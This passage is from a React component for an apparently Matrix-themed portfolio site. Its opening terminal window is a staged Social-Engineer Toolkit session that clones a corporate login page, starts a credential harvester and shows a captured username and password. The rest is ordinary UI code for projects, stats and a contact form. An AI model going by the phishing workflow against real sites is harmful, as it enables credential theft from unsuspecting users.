                  <div>   1) Social-Engineering Attacks</div>
                  <div>   2) Website Attack Vectors</div>
                  <div>   3) Third Party Modules</div>
                  <div>  99) Exit the Social-Engineer Toolkit</div>
                  <div className="text-yellow-400">{`set> 1`}</div>
                  <div className="text-green-400">Select from the menu:</div>
                  <div>   1) Spear-Phishing Attack Vectors</div>
                  <div>   2) Website Attack Vectors</div>
                  <div>   3) Credential Harvester Attack</div>
                  <div>  99) Return back to the main menu.</div>
                  <div className="text-yellow-400">{`set:phishing> 3`}</div>
                  <div className="text-green-400">The credential harvester will clone a website and capture user credentials.</div>
                  <div className="text-yellow-400">{`set:webattack> Enter the URL to clone:`}</div>
                  <div className="text-yellow-400">{`set:webattack:clone> https://matrix-corp.com/login`}</div>
                  <div className="text-green-400">[*] Cloning the website: https://matrix-corp.com/login</div>
                  <div className="text-green-400">[*] Injected the credential harvester into the website.</div>
                  <div className="text-green-400">[*] Website has been successfully cloned to /var/www/html</div>
                  <div className="text-yellow-400">[*] Starting Apache2 server on port 80...</div>
                  <div className="text-green-400">[+] Apache2 server started successfully</div>
                  <div className="text-red-400">[*] Credential harvester listening on 0.0.0.0:80</div>
                  <div className="text-yellow-400">{`[*] Send victims to: http://192.168.1.100`}</div>
                  <div className="text-green-400">[*] Waiting for credentials...</div>
                  <div className="text-red-400">[+] CREDENTIAL CAPTURED!</div>
                  <div className="text-red-400">    Username: admin@matrix-corp.com</div>
                  <div className="text-red-400">    Password: MatrixRedPill2024!</div>
                  <div className="text-red-400">    IP: 192.168.1.50</div>
                  <div className="text-red-400">    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)</div>
                </div>
              </TerminalWindow>

              {/* Hacker Skills Compilation - Red Pill View */}
              <TerminalWindow title="tom@zion:~$ ./compile_hacker_skills.sh --quantum">
                <MatrixSkillBars mode="hacker" />
              </TerminalWindow>
            </>
          )}
          
          {/* GitHub Stats Terminal */}
          <TerminalWindow title="neo@matrix:~$ ./github_scanner.sh --analyze">
            <MatrixGitHubStats username="neo-developer" />
          </TerminalWindow>

          {/* Portfolio Projects Terminal */}
          <TerminalWindow title="neo@matrix:~$ ./portfolio.sh --list">
            <div className="space-y-3">
              {portfolioProjects.map((project, index) => (
                <div key={index} className="flex flex-col md:flex-row md:items-center space-y-2 md:space-y-0 md:space-x-4">
                  <button 
                    className="terminal-button px-4 py-2 rounded text-left matrix-text transition-all duration-300 hover:bg-matrix-green hover:text-black hover:shadow-matrix transform hover:scale-105"
                    onClick={() => handleProjectClick(project.url)}
                    onMouseEnter={() => handleProjectHover(true)}
                    onMouseLeave={() => handleProjectHover(false)}
                    data-testid={`button-project-${index}`}
                  >
                    {'>'} {project.command}
                  </button>
                  <span className="text-xs opacity-60">{project.tech}</span>
                </div>
              ))}
            </div>
          </TerminalWindow>
          
          {/* Matrix Contact Terminal */}
          <TerminalWindow title="neo@matrix:~$ ./contact_protocol.sh --secure">
            <MatrixContactForm />
          </TerminalWindow>
          
        </div>
      </div>
    </div>
  );
}
